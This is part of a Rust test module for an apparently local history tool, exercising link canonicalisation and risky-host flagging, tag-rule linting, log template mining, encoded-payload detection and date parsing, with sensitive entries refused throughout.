        let text = "see https://Example.COM:443/a/../b/?utm_source=x&z=1&a=2#frag and \
                    https://example.com/b?a=2&z=1 again";
        let report = extract_links_text(text).unwrap();
        assert_eq!(report.total_found, 2);
        assert_eq!(report.unique, 1);
        assert_eq!(report.duplicates, 1);
        let link = &report.links[0];
        assert_eq!(link.canonical, "https://example.com/b?a=2&z=1");
        assert_eq!(link.occurrences, 2);
        assert!(link.flags.contains(&LinkFlag::TrackingParamsStripped));
        assert!(link.flags.contains(&LinkFlag::DefaultPortRemoved));
        assert!(link.flags.contains(&LinkFlag::FragmentRemoved));
        assert_eq!(report.domains[0].host, "example.com");
    }

    #[test]
    fn links_strip_credentials_and_sensitive_params() {
        let report =
            extract_links_text("see https://user@example.com/x?session=sessvalue9&ok=1 here")
                .unwrap();
        let link = &report.links[0];
        assert_eq!(link.canonical, "https://example.com/x?ok=1");
        assert!(link.flags.contains(&LinkFlag::UserinfoStripped));
        assert!(link.flags.contains(&LinkFlag::SensitiveParamsStripped));
        let debug = format!("{report:?}");
        assert!(!debug.contains("sessvalue9"));
    }

    #[test]
    fn links_extract_all_shapes_once() {
        let text = "<a href=\"https://a.example.com/1\">x</a> \
                    [docs](https://b.example.com/2) \
                    <https://c.example.com/3> \
                    www.d.example.com/4 \
                    mail me at Person@Example.COM please";
        let report = extract_links_text(text).unwrap();
        assert_eq!(report.unique, 5, "{:?}", report.links);
        assert_eq!(report.total_found, 5);
        let email = report
            .links
            .iter()
            .find(|l| l.kind == LinkKind::Email)
            .unwrap();
        assert_eq!(email.canonical, "mailto:Person@example.com");
        let bare = report
            .links
            .iter()
            .find(|l| l.host == "www.d.example.com")
            .unwrap();
        assert!(bare.flags.contains(&LinkFlag::BareWww));
    }

    #[test]
    fn links_flag_risky_hosts() {
        let report = extract_links_text(
            "http://192.168.1.1/admin https://bit.ly/abc https://xn--nxasmq6b.example/ \
             https://p\u{0430}ypal.example.com/login",
        )
        .unwrap();
        let by_host = |host: &str| report.links.iter().find(|l| l.host == host).unwrap();
        assert!(by_host("192.168.1.1").flags.contains(&LinkFlag::IpHost));
        assert!(by_host("192.168.1.1")
            .flags
            .contains(&LinkFlag::InsecureHttp));
        assert!(by_host("bit.ly").flags.contains(&LinkFlag::ShortenerHost));
        assert!(by_host("xn--nxasmq6b.example")
            .flags
            .contains(&LinkFlag::PunycodeHost));
        let homograph = report
            .links
            .iter()
            .find(|l| l.flags.contains(&LinkFlag::HomographRisk))
            .unwrap();
        assert!(homograph.host.contains("ypal"));
    }

    #[test]
    fn links_percent_and_path_normalisation() {
        let report =
            extract_links_text("see https://example.com/%7euser/%2e%2e/x/./y here").unwrap();
        assert_eq!(report.links[0].canonical, "https://example.com/x/y");
    }

    #[test]
    fn links_sensitive_refused_and_census_excludes() {
        assert!(extract_links_text(SECRET).is_err());
        assert!(extract_links_entry(&secret_entry(9, MON_10)).is_err());
        let h = history(vec![
            entry(1, "https://example.com/a https://example.com/b", MON_10),
            secret_entry(2, MON_10),
            entry(3, "no links here", MON_10),
        ]);
        let census = link_census_history(&h);
        assert_eq!(census.scanned_entries, 2);
        assert_eq!(census.entries_with_links, 1);
        assert_eq!(census.unique, 2);
        assert_eq!(census.domains[0].occurrences, 2);
    }

    // --- Tagging rules ---

    fn sample_rules() -> Vec<TagRule> {
        vec![
            TagRule::new(
                "docs",
                vec![TagMatcher::Domain("example.com".into())],
                vec!["Reading".into(), "docs".into()],
            ),
            TagRule::new(
                "long-notes",
                vec![TagMatcher::MinLines(3)],
                vec!["long".into()],
            ),
        ]
    }

    #[test]
    fn tag_preview_proposes_without_mutating() {
        let h = history(vec![
            entry(1, "read https://docs.example.com/guide later", MON_10),
            entry(2, "one\ntwo\nthree\nfour", MON_10),
            secret_entry(3, MON_10),
        ]);
        let before = h.entries.len();
        let preview = preview_tag_rules(&h, &sample_rules(), MON_10).unwrap();
        assert_eq!(h.entries.len(), before);
        assert_eq!(preview.scanned, 2);
        assert_eq!(preview.changed, 2);
        let first = &preview.assignments[0];
        assert_eq!(first.id, 1);
        assert_eq!(first.add_tags, vec!["docs", "reading"]);
        assert_eq!(first.matched_rules, vec!["docs"]);
        assert!(preview.assignments.iter().all(|a| a.id != 3));
        assert_eq!(preview.rule_hits.iter().map(|h| h.hits).sum::<usize>(), 2);
    }

    #[test]
    fn tag_priority_and_stop() {
        let mut stop_rule = TagRule::new(
            "urgent",
            vec![TagMatcher::Contains("URGENT".into())],
            vec!["urgent".into()],
        );
        stop_rule.priority = 10;
        stop_rule.stop = true;
        let rules = vec![
            TagRule::new(
                "all-notes",
                vec![TagMatcher::Kind(EntryKind::Text)],
                vec!["note".into()],
            ),
            stop_rule,
        ];
        let proposal =
            tag_proposal_for_entry(&entry(1, "urgent: call the bank", MON_10), &rules, MON_10)
                .unwrap();
        assert_eq!(proposal.add_tags, vec!["urgent"]);
        assert_eq!(proposal.matched_rules, vec!["urgent"]);
    }

    #[test]
    fn tag_glob_and_bounds_matchers() {
        let rules = vec![TagRule::new(
            "invoices",
            vec![
                TagMatcher::Glob("invoice-*.pdf".into()),
                TagMatcher::MaxBytes(100),
            ],
            vec!["finance".into()],
        )];
        let hit = tag_proposal_for_entry(&entry(1, "Invoice-2026-12.pdf", MON_10), &rules, MON_10)
            .unwrap();
        assert_eq!(hit.add_tags, vec!["finance"]);
        let miss =
            tag_proposal_for_entry(&entry(2, "receipt-2026.pdf", MON_10), &rules, MON_10).unwrap();
        assert!(miss.add_tags.is_empty());
        // Hostile glob must terminate quickly.
        assert!(!glob_match(
            &"*a*a*a*a*a*a*b".chars().collect::<Vec<_>>(),
            &"a".repeat(200).chars().collect::<Vec<_>>()
        ));
    }

    #[test]
    fn tag_lint_finds_problems() {
        let mut stop_all = TagRule::new("everything", vec![], vec!["all".into()]);
        stop_all.stop = true;
        stop_all.priority = 5;
        let rules = vec![
            stop_all,
            TagRule::new(
                "never",
                vec![TagMatcher::Contains("x".into())],
                vec!["never".into()],
            ),
            TagRule::new(
                "bounds",
                vec![TagMatcher::MinBytes(100), TagMatcher::MaxBytes(10)],
                vec!["b".into()],
            ),
        ];
        let issues = lint_tag_rules(&rules);
        let kinds: Vec<TagRuleIssueKind> = issues.iter().map(|i| i.kind).collect();
        assert!(kinds.contains(&TagRuleIssueKind::MatchAll));
        assert!(kinds.contains(&TagRuleIssueKind::Unreachable));
        assert!(kinds.contains(&TagRuleIssueKind::ContradictoryBounds));
    }

    #[test]
    fn tag_sensitive_pattern_refused() {
        let rules = vec![TagRule::new(
            "probe",
            vec![TagMatcher::Contains(SECRET.into())],
            vec!["x".into()],
        )];
        assert!(lint_tag_rules(&rules)
            .iter()
            .any(|i| i.kind == TagRuleIssueKind::SensitivePattern));
        let h = history(vec![entry(1, "hello", MON_10)]);
        assert!(preview_tag_rules(&h, &rules, MON_10).is_err());
        assert!(tag_proposal_for_entry(&secret_entry(2, MON_10), &sample_rules(), MON_10).is_err());
    }

    // --- Log mining ---

    #[test]
    fn log_templates_mask_variables() {
        let text = "\
2026-12-14T10:00:00 INFO request 123 completed in 45 ms
2026-12-14T10:00:01 INFO request 124 completed in 51 ms
2026-12-14T10:00:02 ERROR request 125 failed for user \"bob\" from 10.0.0.9
2026-12-14T10:00:03 ERROR request 126 failed for user \"amy\" from 10.0.0.10";
        let report = log_report_text(text).unwrap();
        assert_eq!(report.lines, 4);
        assert_eq!(report.parsed_lines, 4);
        assert_eq!(report.level_counts[LogLevel::Info.index()], 2);
        assert_eq!(report.level_counts[LogLevel::Error.index()], 2);
        assert_eq!(report.distinct_templates, 2);
        assert_eq!(report.templates[0].count, 2);
        let debug = format!("{:?}", report.templates);
        assert!(!debug.contains("bob"));
        assert!(!debug.contains("10.0.0.9"));
        assert_eq!(report.span_secs, Some(3));
        assert!((report.error_rate - 0.5).abs() < 1e-9);
    }

    #[test]
    fn log_error_bursts_detected() {
        let mut lines: Vec<String> = (0..10)
            .map(|i| format!("2026-12-14T10:00:{i:02} INFO heartbeat ok"))
            .collect();
        for i in 0..6 {
            lines.push(format!(
                "2026-12-14T10:01:{i:02} ERROR disk write failed code {i}"
            ));
        }
        lines.push("2026-12-14T10:02:00 INFO recovered".into());
        let report = log_report_text(&lines.join("\n")).unwrap();
        assert_eq!(report.bursts.len(), 1);
        assert_eq!(report.bursts[0].errors, 6);
        assert_eq!(report.bursts[0].start_line, 10);
    }

    #[test]
    fn log_uuid_and_kv_masking() {
        let text = "WARN session 550e8400-e29b-41d4-a716-446655440000 user_id=98765 slow";
        let report = log_report_text(text).unwrap();
        assert_eq!(
            report.templates[0].template,
            "session <uuid> user_id=<val> slow"
        );
        assert_eq!(report.templates[0].max_level, LogLevel::Warn);
    }

    #[test]
    fn log_sensitive_refused_and_census_excludes() {
        assert!(log_report_text(SECRET).is_err());
        assert!(log_report_entry(&secret_entry(9, MON_10)).is_err());
        let log = "2026-12-14T10:00:00 INFO start\n2026-12-14T10:00:01 ERROR boom 1\n2026-12-14T10:00:02 INFO end";
        let h = history(vec![
            entry(1, log, MON_10),
            secret_entry(2, MON_10),
            entry(3, "just a note", MON_10),
        ]);
        let census = log_census_history(&h);
        assert_eq!(census.scanned_entries, 2);
        assert_eq!(census.log_like_entries, 1);
        assert_eq!(census.total_lines, 3);
    }

    // --- Payload forensics ---

    const JSON_B64: &str =
        "eyJoZWxsbyI6IndvcmxkIiwibWVzc2FnZSI6InRoaXMgaXMgYSBsb25nZXIganNvbiBwYXlsb2FkIGZvciB0ZXN0aW5nIHB1cnBvc2VzIn0=";

    #[test]
    fn payload_base64_json_sniffed_not_revealed() {
        let report = scan_payloads_text(&format!("payload: {JSON_B64} end")).unwrap();
        assert_eq!(report.payloads.len(), 1);
        let payload = &report.payloads[0];
        assert_eq!(payload.encoding, PayloadEncoding::Base64);
        assert_eq!(payload.kind, PayloadKind::Json);
        assert_eq!(payload.layers, 1);
        assert!(payload.entropy_bits > 3.0 && payload.entropy_bits <= 8.0);
        assert!(!format!("{report:?}").contains("hello"));
    }

    #[test]
    fn payload_data_uri_and_mime_mismatch() {
        // 1x1 transparent PNG.
        let png = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8Xw8AAwMCAO+ip1sAAAAASUVORK5CYII=";
        let report = scan_payloads_text(&format!("img data:image/png;base64,{png} done")).unwrap();
        assert_eq!(report.payloads.len(), 1);
        assert_eq!(report.payloads[0].encoding, PayloadEncoding::DataUri);
        assert_eq!(report.payloads[0].kind, PayloadKind::Png);
        assert!(!report.payloads[0].mime_mismatch);
        let report = scan_payloads_text(&format!("img data:image/jpeg;base64,{png} done")).unwrap();
        assert!(report.payloads[0].mime_mismatch);
    }

    #[test]
    fn payload_hex_and_nested_layers() {
        let hex = "68656c6c6f2068657820776f726c642c207468697320697320612068657820656e636f646564207061796c6f616420666f722074657374732121";
        let report = scan_payloads_text(&format!("blob {hex}")).unwrap();
        assert_eq!(report.payloads.len(), 1);
        assert_eq!(report.payloads[0].encoding, PayloadEncoding::Hex);
        assert_eq!(report.payloads[0].kind, PayloadKind::Text);
        let nested = "d3JhcHBlciB0ZXh0IGV5Sm9aV3hzYnlJNkluZHZjbXhrSWl3aWJXVnpjMkZuWlNJNkluUm9hWE1nYVhNZ1lTQnNiMjVuWlhJZ2FuTnZiaUJ3WVhsc2IyRmtJR1p2Y2lCMFpYTjBhVzVuSUhCMWNuQnZjMlZ6SW4wPSBlbmQgb2Ygd3JhcHBlciwgcGFkZGluZyBwYWRkaW5nIHBhZGRpbmc=";
        let report = scan_payloads_text(&format!("blob {nested} end")).unwrap();
        assert_eq!(report.payloads.len(), 1);
        assert_eq!(report.payloads[0].layers, 2);
    }

    #[test]
    fn payload_sensitive_decoding_dropped_silently() {
        // base64 of "password: hunter2secret and more text..."
        // Proof round 4: an embedded encoding of a secret
        // assignment makes the whole entry sensitive, so the
        // scanner refuses it outright (fail-closed) instead
        // of scanning and dropping the payload.
        let encoded = "cGFzc3dvcmQ6IGh1bnRlcjJzZWNyZXQgYW5kIG1vcmUgdGV4dCBoZXJlIHRvIHBhZCB0aGUgYmxvY2sgb3V0IGZ1bGx5";
        assert!(scan_payloads_text(&format!("note {encoded}")).is_err());
        assert!(scan_payloads_text(SECRET).is_err());
        assert!(scan_payloads_entry(&secret_entry(9, MON_10)).is_err());
    }

    #[test]
    fn payload_prose_is_not_a_payload() {
        let report = scan_payloads_text(
            "the quick brown fox jumps over the lazy dog repeatedly and happily",
        )
        .unwrap();
        assert!(report.payloads.is_empty());
        let h = history(vec![
            entry(1, &format!("data {JSON_B64}"), MON_10),
            secret_entry(2, MON_10),
        ]);
        let census = payload_census_history(&h);
        assert_eq!(census.scanned_entries, 1);
        assert_eq!(census.total_payloads, 1);
        assert_eq!(census.by_kind[0].0, PayloadKind::Json);
    }

    // --- Date mentions ---

    #[test]
    fn dates_absolute_and_named() {
        let mentions = extract_date_mentions_text(
            "meet 2026-12-20 09:30, party Jan 5, 2027, x 3 Mar 2027",
            MON_10,
        )
        .unwrap();
        assert_eq!(mentions.len(), 3);
        assert_eq!(mentions[0].kind, MentionKind::DateTime);
        assert_eq!(mentions[0].in_days, 6);
        assert!(!mentions[0].overdue);
        assert_eq!(mentions[1].kind, MentionKind::AbsoluteDate);
        assert!(mentions[2].epoch_secs > mentions[1].epoch_secs);
    }

    #[test]
    fn dates_relative_and_weekday() {
        // MON_10 is Monday 2026-12-14.
        let mentions = extract_date_mentions_text(
            "due tomorrow, review next friday, sent 2 days ago, in 3 weeks",
            MON_10,
        )
        .unwrap();
        assert_eq!(mentions.len(), 4);
        let by_label = |label: &str| mentions.iter().find(|m| m.label == label).unwrap();
        assert_eq!(by_label("tomorrow").in_days, 1);
        assert_eq!(by_label("next friday").in_days, 4);
        assert_eq!(by_label("2 days ago").in_days, -2);
        assert!(by_label("2 days ago").overdue);
        assert_eq!(by_label("in 3 weeks").in_days, 21);
    }

    #[test]
    fn dates_invalid_rejected_and_leap_years() {
        let mentions =
            extract_date_mentions_text("bad 2026-02-30 and 2026-13-01, good 2028-02-29", MON_10)
                .unwrap();
        assert_eq!(mentions.len(), 1);
        assert_eq!(mentions[0].label, "2028-02-29");
        assert!(epoch_from_civil(2026, 2, 29, 0, 0, 0).is_none());
        assert!(epoch_from_civil(2028, 2, 29, 0, 0, 0).is_some());
        assert_eq!(weekday_of_epoch_day(MON_10.div_euclid(DAY)), 0);
    }

    #[test]
    fn dates_time_only_and_agenda() {
        let mentions = extract_date_mentions_text("standup 09:15 daily", MON_10).unwrap();
        assert_eq!(mentions.len(), 1);
        assert_eq!(mentions[0].kind, MentionKind::TimeOnly);
        assert!(mentions[0].overdue); // 09:15 < 10:00 same day
        let h = history(vec![
            entry(1, "deadline 2026-12-20", MON_10),
            entry(2, "was due yesterday", MON_10),
            secret_entry(3, MON_10),
        ]);
        let agenda = agenda_history(&h, MON_10, 10).unwrap();
        assert_eq!(agenda.scanned_entries, 2);
        assert_eq!(agenda.total_mentions, 2);
        assert_eq!(agenda.overdue, 1);
        assert_eq!(agenda.upcoming, 1);
        assert_eq!(agenda.items[0].entry_id, 2); // soonest first
        assert!(agenda_history(&h, MON_10, 0).is_err());
        assert!(extract_date_mentions_entry(&secret_entry(9, MON_10), MON_10).is_err());
        assert!(extract_date_mentions_text(SECRET, MON_10).is_err());
    }

    #[test]
    fn leap16_hostile_inputs_do_not_panic() {
        let repeated = "ERROR\n".repeat(500);
        let texts = [
            "🦀🦀🦀 https://🦀.example/🦀?x=🦀",
            "data:;base64,!!!!",
            "data:image/png;base64,",
            "2026-99-99 99:99 in 999999999 days next funday",
            "\u{202e}evil https://example.com",
            repeated.as_str(),
        ];
        for text in texts {
            let _ = shell_lint_text(text);
            let _ = extract_links_text(text);
            let _ = log_report_text(text);
            let _ = scan_payloads_text(text);
            let _ = extract_date_mentions_text(text, MON_10);
        }
    }
}
